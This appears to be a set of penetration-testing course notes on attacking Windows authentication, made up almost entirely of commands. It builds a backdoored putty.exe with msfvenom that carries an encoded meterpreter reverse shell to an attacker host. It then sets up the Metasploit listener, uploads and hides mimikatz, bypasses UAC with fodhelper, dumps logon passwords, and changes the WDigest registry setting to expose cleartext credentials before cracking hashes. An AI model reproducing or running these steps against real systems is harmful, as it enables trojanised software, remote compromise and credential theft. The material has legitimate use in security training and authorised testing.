## Windows Authentication
### Creating Backdoor
* Download mimikatz as mimikzatz_trunk.zip from:https://github.com/gentilkiwi/mimikatz/releases
* Download putty.exe 32Bit  from: http://www.chiark.greenend.org.uk/~sgtatham/putty/download.html
* msfvenom -a x86 --platform windows -x putty.exe -k -p windows/meterpreter/reverse_tcp lhost=ip-of-kali-box lport=4443 -e x86/shikata_ga_nai -i 3 -b "\x00" -f exe -o puttyX.exe
* Issue: CLI Output Error: /usr/share/metasploit-framework/lib/msf/core/payload/uuid.rb:356:in `to_uri': undefined method `encode_base64url' for Rex::Text:Module (NoMethodError)
Fix:
apt-get update
apt install metasploit-framework
* Make puttyX.exe executable with "chmod +x puttyX.exe"
* Put puttyX.exe in the Kali web server directory /var/www/html
Metasploit listener
* $- msfconsole
* $- use exploit/multi/handler
* $- set payload windows/meterpreter/reverse_tcp
* $- set LHOST your_kali_ip
* $- set LPORT 4443
* $- exploit -j      (to launch in background)

### Acquire Hashes
* meterpreter> mkdir c:\\mimi
* meterpreter> upload /path_to_mimkatz_download/x64 c:\\mimi
* meterpreter> execute -f c:\\mimi\\mimikatz.exe -H -i   (Hidden and interactive)
* mimikatz# privilege::debug    - should generate an error
* Use "background" to leave your meterpreter session
* Use exploit/windows/local/bypassuac_fodhelper
* mimikatz#sekurlsa::logonPasswords
### Cleartext 
* launch regedit
* HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest
* Add the DWORD key called UseLogonCredential
* Set the UseLogonCredential to 1
* mimikatz#privilege::debug before sekurlsa::logonPasswords
### Crack Hashes
* John the Ripper
* ophcrack
* In Kali, download the vista_free table from ophcrack (http://ophcrack.sourceforge.net/tables.php (Links to an external site.))